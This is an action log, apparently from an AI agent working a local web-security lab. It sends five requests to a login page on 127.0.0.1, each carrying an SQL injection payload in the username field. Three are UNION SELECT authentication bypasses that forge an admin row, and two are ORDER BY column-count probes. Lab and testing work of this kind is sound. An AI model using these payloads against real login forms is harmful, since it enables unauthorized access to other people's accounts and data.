# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"union2_cols","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT 'admin',MD5('pass1234') -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"2 列 UNION 尝试","tool_name":"do_http_request"},{"identifier":"union3_cols_a","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT 1,'admin',MD5('pass1234') -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"3 列 UNION 尝试(id,username,password)","tool_name":"do_http_request"},{"identifier":"union3_cols_b","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT 'admin',MD5('pass1234'),'z' -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"3 列 UNION 尝试(username,password,x)","tool_name":"do_http_request"},{"identifier":"order_by_2","params":{"form":{"password":"pass1234","submit":"submit","username":"admin' ORDER BY 2 -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"列数探测 ORDER BY 2","tool_name":"do_http_request"},{"identifier":"order_by_3","params":{"form":{"password":"pass1234","submit":"submit","username":"admin' ORDER BY 3 -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"列数探测 ORDER BY 3","tool_name":"do_http_request"}],"identifier":"union_login_attempt"}
```

